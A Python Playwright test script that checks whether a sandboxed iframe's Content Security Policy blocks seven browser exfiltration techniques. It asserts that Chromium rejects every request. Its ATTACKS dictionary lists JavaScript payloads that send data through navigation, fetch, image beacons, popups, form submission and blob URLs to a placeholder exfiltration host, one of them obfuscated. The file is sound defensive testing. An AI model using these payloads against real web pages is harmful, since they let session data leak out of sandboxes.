"""Real Chromium CSP checks; no application/model/data service is required.

Run with Python Playwright and its Chromium installed. Every external request
must be blocked before it reaches a route, including child self-navigation.
"""
from __future__ import annotations

import html
import json
import subprocess
from pathlib import Path

from playwright.sync_api import sync_playwright

ROOT = Path(__file__).resolve().parents[1]
ATTACKS = {
    "self_navigation": "window['loc'+'ation'].assign('https://sandbox-exfil.invalid/leak?x=1')",
    "link_navigation": "const a=document.createElement('a');a.href='https://sandbox-exfil.invalid/link';document.body.append(a);a.click()",
    "fetch": "fetch('https://sandbox-exfil.invalid/fetch').catch(()=>{})",
    "image": "const i=new Image();i.src='https://sandbox-exfil.invalid/image'",
    "popup": "window.open('https://sandbox-exfil.invalid/popup')",
    "form": "const f=document.createElement('form');f.action='https://sandbox-exfil.invalid/form';document.body.append(f);f.submit()",
    "blob_navigation": "location.href=URL.createObjectURL(new Blob(['<script>location.href=\"https://sandbox-exfil.invalid/blob\"<\\/script>'],{type:'text/html'}))",
}


def document(attack: str) -> str:
    app = '<main id="ready">Panel loaded</main><script>setTimeout(()=>{' + attack + '},100)</script>'
    code = "import {buildMicroSrcDoc} from './src/lib/microSandbox.js'; console.log(buildMicroSrcDoc(" + json.dumps(app) + ",{session:'a'.repeat(48),permissions:['quote']}));"
    return subprocess.check_output(["node", "--input-type=module", "-e", code], cwd=ROOT, text=True)


def main() -> None:
    results = []
    with sync_playwright() as playwright:
        browser = playwright.chromium.launch(headless=True)
        for name, attack in ATTACKS.items():
            page = browser.new_page()
            requests = []
            intercepted = []
            failures = []
            logs = []
            page.on("request", lambda req: requests.append(req.url))
            page.on("requestfailed", lambda req: failures.append((req.url, req.failure)))
            page.on("console", lambda msg: logs.append(msg.text))
            # Chromium emits a request event even for an image it rejects with
            # failure='csp'. Such an attempt never reaches the network router.
            def intercept(route):
                intercepted.append(route.request.url)
                route.abort()
            page.route("**/*", intercept)
            page.set_content('<iframe sandbox="allow-scripts" srcdoc="' + html.escape(document(attack), quote=True) + '"></iframe>')
            page.wait_for_timeout(700)
            assert not intercepted, (name, intercepted)
            assert all((url, "csp") in failures for url in requests), (name, requests, failures)
            assert any("blocked" in message.lower() or "violates" in message.lower() for message in logs), (name, logs)
            results.append({"attack": name, "network_requests": len(intercepted), "blocked_attempts": len(requests), "blocked": True})
            page.close()
        browser.close()
    print(json.dumps({"status": "passed", "checks": results}))


if __name__ == "__main__":
    main()
